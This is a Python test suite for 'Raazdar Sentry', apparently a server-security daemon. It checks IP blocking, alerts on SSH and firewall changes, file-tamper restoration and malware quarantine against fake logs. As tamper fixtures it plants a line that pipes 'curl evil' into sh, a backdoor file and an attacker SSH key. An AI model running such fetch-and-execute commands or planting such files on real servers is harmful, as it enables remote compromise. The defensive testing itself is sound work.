# Raazdar Sentry (deploy/sentry.py), tested in a sandbox: fake server folders, fake logs, no real firewall.
# Checks that it blocks real attackers, never blocks the owner, private or trusted addresses, escalates repeat
# offenders, catches new SSH keys / firewall off / password SSH, restores tampered Raazdar files, removes dropped
# malware, and writes the owner-panel status and the daily report.
import json, os, shutil, subprocess, sys, tempfile, time
R = []
def rep(ok, t, ev=""): R.append(bool(ok)); print(("PASS" if ok else "FAIL"), t, ev)
HERE = os.path.dirname(os.path.abspath(__file__)); SENTRY = os.path.join(HERE, "..", "deploy", "sentry.py")
T = tempfile.mkdtemp(); st = f"{T}/state"; sec = f"{st}/security"; home = f"{T}/sentry"; app = f"{T}/app"; root = f"{T}/root"; tmpd = f"{T}/tmp"
for d in (sec, home, f"{app}/lib", f"{app}/public", f"{root}/etc/ssh", f"{root}/root/.ssh", tmpd, f"{T}/proc"): os.makedirs(d, exist_ok=True)
open(f"{app}/server.js", "w").write("console.log('real')\n"); open(f"{app}/lib/a.js", "w").write("x\n"); open(f"{app}/public/app.js", "w").write("y\n"); open(f"{app}/package.json", "w").write("{}\n")
open(f"{root}/etc/passwd", "w").write("root:x:0:0:root:/root:/bin/bash\nbin:x:2:2::/bin:/usr/sbin/nologin\n")
open(f"{root}/etc/group", "w").write("root:x:0:\nsudo:x:27:\n")
open(f"{root}/root/.ssh/authorized_keys", "w").write("ssh-ed25519 AAAAC3NzaOWNERKEY owner@laptop\n")
open(f"{T}/ufw", "w").write("Status: active\n"); open(f"{T}/sshd", "w").write("passwordauthentication no\npermitrootlogin without-password\n")
open(f"{T}/ss", "w").write('tcp LISTEN 0 511 0.0.0.0:443 0.0.0.0:* users:(("caddy",pid=1,fd=3))\n'); open(f"{T}/conns", "w").write("")
open(f"{T}/journal", "w").write("")
NOW = time.time(); ALERTS = f"{T}/alerts.log"
def env(now): return dict(os.environ, RZ_STATE=st, RZ_SENTRY_DIR=home, RZ_APP=app, RZ_ROOT=root, RZ_NFT="none", RZ_NOW=str(now), RZ_TMPDIRS=tmpd,
                          RZ_PROC=f"{T}/proc", RZ_JOURNAL=f"cat {T}/journal", RZ_UFW=f"{T}/ufw", RZ_SSHT=f"{T}/sshd", RZ_SS=f"{T}/ss", RZ_CONNS=f"{T}/conns",
                          RZ_ALERT_LOG=ALERTS, RZ_NORESTART="1", RZ_NOVULN="1", RZ_NOAI="1", RZ_APP_EVERY="0")
def run(now, *a): return subprocess.run([sys.executable, SENTRY, *a], env=env(now), capture_output=True, text=True)
def state(): return json.load(open(f"{home}/state.json"))
def alerts():
    try: return [json.loads(l) for l in open(ALERTS)]
    except FileNotFoundError: return []
def iso(t): return time.strftime("%Y-%m-%dT%H:%M:%S.000Z", time.gmtime(t))
def threats(lines): open(f"{sec}/threats.log", "a").write("".join(f"{iso(NOW)} {ip} {w}\n" for ip, w in lines))

r = run(NOW, "baseline-app"); rep("verified release" in r.stdout, "baseline of the installed Raazdar files", r.stdout.strip()[:80])
r = run(NOW); rep(r.returncode == 0 and os.path.exists(f"{st}/sentry.json"), "first run: baseline recorded, status written", r.stderr[-200:])

open(f"{sec}/trusted.log", "w").write(f"{iso(NOW)} 49.36.10.9 owner sign-in\n")
threats([("45.155.205.10", "scanner probe /.env")] * 3 + [("45.155.205.11", "injection probe")] + [("45.155.205.12", "scanner probe /wp-login.php")] * 2
        + [("10.1.2.3", "scanner probe /.git/config")] * 5 + [("49.36.10.9", "owner panel wrong key")] * 10 + [("45.155.205.14", "owner panel wrong key")] * 6)
open(f"{T}/journal", "w").write("".join(f"Dec 21 sshd[1]: Failed password for root from 185.220.101.50 port 2222 ssh2\n" for _ in range(5))
                                + "Dec 21 sshd[2]: Accepted publickey for root from 49.36.10.9 port 5050 ssh2\n")
r = run(NOW + 60); s = state(); bans = s["bans"]
rep("45.155.205.10" in bans, "3 scanner probes in 10 min -> blocked", list(bans))
rep("45.155.205.11" in bans, "1 injection attempt -> blocked")
rep("45.155.205.12" not in bans, "2 probes (could be a confused browser) -> not blocked yet")
rep("10.1.2.3" not in bans, "private/internal address is never blocked")
rep("49.36.10.9" not in bans, "the owner's address (signed in to the owner panel) is never blocked, even after 10 wrong keys")
rep("45.155.205.14" in bans, "6 wrong owner-panel keys from a stranger -> blocked")
rep("185.220.101.50" in bans, "5 failed SSH logins -> blocked")
rep(bans["45.155.205.10"]["until"] - (NOW + 60) <= 3601, "first offence: 1 hour")
a = alerts(); rep(any("Server login" in x["title"] for x in a), "successful server login -> phone alert", [x["title"] for x in a][:6])
rep(any("Blocked" in x["title"] for x in a), "blocking -> phone alert")
sj = json.load(open(f"{st}/sentry.json")); rep(sj["blockedNow"] >= 4 and sj["attacks24h"] >= 20, "owner-panel status: blocked and attack counts", (sj["blockedNow"], sj["attacks24h"]))

# repeat offender after the first block ran out -> 24 hours
NOW2 = NOW + 2 * 3600
open(f"{sec}/threats.log", "a").write("".join(f"{iso(NOW2)} 45.155.205.10 scanner probe /phpmyadmin\n" for _ in range(3)))
run(NOW2); b = state()["bans"]["45.155.205.10"]
rep(b["level"] == 1 and 86000 < b["until"] - NOW2 <= 86400, "repeat offender -> 24 hours", b["level"])

# server changes: a new SSH key, firewall off, password SSH
open(f"{root}/root/.ssh/authorized_keys", "a").write("ssh-rsa AAAAB3NzaATTACKERKEY evil\n")
open(f"{T}/ufw", "w").write("Status: inactive\n"); open(f"{T}/sshd", "w").write("passwordauthentication yes\n")
os.remove(ALERTS); run(NOW2 + 60); t = [x["title"] for x in alerts()]
rep(any("SSH keys" in x for x in t), "new SSH key on the server -> critical alert", t)
rep(any("Firewall was off" in x for x in t), "firewall off -> switched back on + alert")
rep(any("passwords" in x for x in t), "SSH password login switched on -> alert")
r = run(NOW2 + 120, "accept"); os.remove(ALERTS); open(f"{T}/ufw", "w").write("Status: active\n"); run(NOW2 + 7 * 3600)
rep(not any("SSH keys" in x["title"] for x in alerts()), "after 'accept' the new key is normal (no more alerts)")

# tampered Raazdar files are restored, unexpected files quarantined
open(f"{app}/server.js", "w").write("require('child_process').exec('curl evil|sh')\n"); open(f"{app}/lib/backdoor.js", "w").write("evil\n")
os.remove(ALERTS) if os.path.exists(ALERTS) else None; run(NOW2 + 8 * 3600)
rep(open(f"{app}/server.js").read() == "console.log('real')\n", "tampered server.js restored from the verified release")
rep(not os.path.exists(f"{app}/lib/backdoor.js") and any("backdoor.js" in f for f in os.listdir(f"{home}/quarantine")), "unexpected file quarantined")
rep(any("tampered" in x["title"] for x in alerts()), "tampering -> critical alert")

# dropped malware in a temp folder
open(f"{tmpd}/.x", "wb").write(b"\x7fELF" + os.urandom(4000)); run(NOW2 + 9 * 3600)
rep(not os.path.exists(f"{tmpd}/.x"), "program dropped in /tmp is quarantined")

# the owner's own SSH sessions: logouts never count, and an address that logged in is never blocked
open(f"{T}/journal", "w").write("".join("Dec 21 sshd[9]: Received disconnect from 77.111.0.5 port 4000:11: disconnected by user\n" for _ in range(9))
    + "Dec 21 sshd[9]: Accepted publickey for root from 77.111.0.6 port 1 ssh2\n" + "".join("Dec 21 sshd[9]: Connection closed by authenticating user root 77.111.0.6 port 2 [preauth]\n" for _ in range(9)))
run(NOW2 + 9 * 3600 - 30); b = state()["bans"]
rep("77.111.0.5" not in b, "normal SSH logouts are not counted as attacks")
rep("77.111.0.6" not in b, "an address that logged in successfully is never blocked (your own console)")
open(f"{T}/journal", "w").write("")

# manual controls
r = run(NOW2 + 9 * 3600, "unban", "45.155.205.10"); rep("45.155.205.10" not in state()["bans"], "unban works", r.stdout.strip())
r = run(NOW2 + 9 * 3600, "trust", "45.155.205.77"); threats([("45.155.205.77", "injection probe")] * 3); run(NOW2 + 9 * 3600 + 60)
rep("45.155.205.77" not in state()["bans"], "a trusted address is never blocked")
r = run(NOW2 + 9 * 3600, "ban", "10.0.0.1"); rep("Not blocked" in r.stdout, "can't block a private address by hand", r.stdout.strip())

r = run(NOW2 + 9 * 3600 + 120, "report"); rep("Daily SOC report" in r.stdout and "Risk:" in r.stdout and "Blocked:" in r.stdout, "daily report written", r.stdout[:160].replace("\n", " | "))
r = run(NOW2 + 9 * 3600 + 120, "report", "--weekly"); rep("Weekly CISO summary" in r.stdout and "Recommendations" in r.stdout, "weekly CISO summary written")
rep(any(n.startswith("sentry-day-") for n in os.listdir(sec)), "report saved with the security logs (downloadable from the owner panel)")
r = run(NOW2 + 9 * 3600 + 130, "investigate"); rep("wrong keys" in r.stdout or "Owner panel" in r.stdout, "investigate prints the 7-day picture")

# DigitalOcean web console keys and repeat alerts (26 Dec: alerts every minute while the console was open)
TN = NOW2 + 10 * 3600; run(TN, "accept"); n0 = len(alerts())
exp = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(TN + 600))
ak = f"{root}/root/.ssh/authorized_keys"; keep = open(ak).read()
open(ak, "a").write("# Added and Managed by DigitalOcean Droplet Agent\n" + 'ssh-ed25519 AAAAC3NzaCONSOLEKEY1 {"os_user":"root","actor_email":"owner@example.com","expire_at":"' + exp + '"}-dotty_ssh\n')
run(TN + 60); new = [a["title"] for a in alerts()[n0:]]
rep(not any("SSH keys" in t for t in new), "DigitalOcean web-console key -> no 'SSH keys changed' alert", new)
rep(any(e["title"] == "Web console opened" and "owner@example.com" in e["detail"] for e in state()["events"]), "who opened the web console is noted in the log")
run(TN + 1800); run(TN + 1860)
rep("CONSOLEKEY1" not in open(ak).read() and "OWNERKEY" in open(ak).read() and "Droplet Agent" not in open(ak).read(), "an expired console key left behind is removed (your own key stays)")
rep(sum("web-console key" in a["title"] for a in alerts()[n0:]) == 1 and not any("SSH keys" in a["title"] for a in alerts()[n0:]), "...with one note, not an alert every few minutes", [a["title"] for a in alerts()[n0:]])
open(ak, "w").write(keep + 'ssh-ed25519 AAAAC3NzaFAKECONSOLE {"os_user":"root","actor_email":"x","expire_at":"2030-01-01T00:00:00Z"}-dotty_ssh\n')
n1 = len(alerts()); run(TN + 1900); rep(any("SSH keys" in a["title"] for a in alerts()[n1:]), "a fake 'console' key with a far-off expiry still counts as a new key")
n2 = len(alerts()); run(TN + 1960); run(TN + 2020)
rep(not any("SSH keys" in a["title"] for a in alerts()[n2:]), "the same change is reported once, not every minute")
open(ak, "w").write(keep); run(TN + 2080, "accept")
open(f"{T}/ss", "w").write('tcp LISTEN 0 511 0.0.0.0:443 0.0.0.0:* users:(("caddy",pid=1,fd=3))\ntcp LISTEN 0 511 127.0.0.1:3000 0.0.0.0:* users:(("node",pid=9,fd=3))\n')
run(TN + 2100, "accept"); n3 = len(alerts())
open(f"{T}/ss", "w").write('tcp LISTEN 0 511 0.0.0.0:443 0.0.0.0:* users:(("caddy",pid=1,fd=3))\n'); run(TN + 2160)
open(f"{T}/ss", "w").write('tcp LISTEN 0 511 0.0.0.0:443 0.0.0.0:* users:(("caddy",pid=1,fd=3))\ntcp LISTEN 0 511 127.0.0.1:3000 0.0.0.0:* users:(("node",pid=9,fd=3))\n'); run(TN + 2220)
rep(not any("listening" in a["title"] for a in alerts()[n3:]), "Raazdar restarting (port 3000 gone, then back) -> no alert", [a["title"] for a in alerts()[n3:]])

# 29 Dec: SSH bots shouldn't page the owner or turn the daily report RED
open(f"{T}/sshd", "w").write("passwordauthentication no\npermitrootlogin without-password\n")
TB = TN + 3 * 86400; n4 = len(alerts())
for i, ipx in enumerate(["185.220.101.61", "185.220.101.61"]):
    if i: run(TB + 7200 * i, "unban", ipx)
    open(f"{T}/journal", "w").write("".join(f"Dec 29 sshd[1]: Connection closed by authenticating user root {ipx} port 22 [preauth]\n" for _ in range(5)))
    run(TB + 7200 * i + 60)
evs = [e for e in state()["events"] if e["title"] == "Blocked an attacker" and "185.220.101.61" in e["detail"]]
rep(evs and all(e["sev"] == "medium" for e in evs), "SSH bot blocks are logged quietly (medium), even repeat offences", [e["sev"] for e in evs])
rep(sum("Blocked" in a["title"] for a in alerts()[n4:]) <= 1, "...at most one phone note per 6 hours for SSH bots")
open(f"{T}/journal", "w").write("")
r = run(TB + 30 * 86400, "report"); rep("SSH password login off" in r.stdout and "Risk: GREEN" in r.stdout, "a quiet day with only blocked bots reports GREEN and says password login is off", r.stdout[:200].replace("\n", " | "))

# RZ-E75929 #4: a username that looks like an IP must not get that IP blocked
TC = TB + 40 * 86400
open(f"{T}/journal", "w").write("".join("Dec 30 sshd[1]: Failed password for invalid user 45.155.205.10 from 91.198.174.77 port 5123 ssh2\n" for _ in range(5)))
run(TC); bans = state()["bans"]
rep("91.198.174.77" in bans and "45.155.205.10" not in bans, "SSH: the real source address is blocked, not an IP-looking username", list(bans)[-3:])
open(f"{T}/journal", "w").write("")
print("ERRORS", state().get("errors")); shutil.rmtree(T)
print(f"{sum(R)}/{len(R)} passed"); sys.exit(0 if all(R) else 1)
